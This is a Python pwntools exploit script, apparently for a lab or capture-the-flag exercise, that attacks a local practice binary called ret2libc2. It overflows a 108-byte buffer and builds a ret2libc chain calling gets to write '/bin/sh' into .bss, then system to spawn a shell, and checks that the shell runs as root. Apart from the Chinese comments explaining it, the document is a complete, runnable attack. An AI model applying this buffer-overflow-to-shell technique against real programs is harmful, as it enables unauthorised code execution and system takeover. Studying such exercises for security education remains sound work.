#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2libc2 —— 实验 2A 第 5 题
目标：二进制里没有任何 "/bin/sh"，但有 gets 和 system。
      先用 gets 把 "/bin/sh" 写进 .bss 的 buf2，再调 system(buf2)。
      中间要垫一个 pop;ret gadget，把 gets 的参数槽吃掉（保持栈平衡）。
运行：python3 ret2libc2.py [-i]
"""
import os
import sys
from pwn import *

HERE = os.path.dirname(os.path.abspath(__file__))
TARGET = os.path.normpath(os.path.join(HERE, '..', 'targets', 'ret2libc2'))

context(log_level='info', arch='i386', os='linux')
elf = ELF(TARGET, checksec=False)

OFFSET = 108

def main():
    gets_plt   = elf.plt['gets']
    system_plt = elf.plt['system']
    buf2       = elf.symbols['buf2']
    pop_ebx    = next(elf.search(asm('pop ebx; ret')))

    log.info('gets@plt   = %#x', gets_plt)
    log.info('system@plt = %#x', system_plt)
    log.info('buf2(.bss) = %#x', buf2)
    log.info('pop ebx;ret= %#x', pop_ebx)

    p = process(TARGET)
    p.recvuntil(b'challenge!\n')

    # 第一段：gets(buf2) 读入 "/bin/sh"
    # 第二段：system(buf2)
    # 中间的 pop_ebx;ret 负责把 gets 的参数槽 pop 掉，让 system 的参数正好落在 buf2 上
    payload = flat(
        b'A' * OFFSET,
        gets_plt, pop_ebx, buf2,     # gets(buf2)
        system_plt, 0xdeadbeef, buf2 # system(buf2)
    )
    p.sendline(payload)
    p.sendline(b'/bin/sh')           # 这一行会被 gets 读进 buf2

    if '-i' in sys.argv:
        p.interactive()
        return

    sleep(0.3)   # 等 shell 起来：gets 会预读 stdin，立刻发命令可能被吞掉
    p.sendline(b'echo PWNED_ret2libc2; id; echo DONE_ret2libc2')
    out = p.recvuntil(b'DONE_ret2libc2', timeout=5)
    print(out.decode('utf-8', 'replace').strip())
    assert b'uid=0' in out
    log.success('ret2libc2 利用成功')

if __name__ == '__main__':
    main()
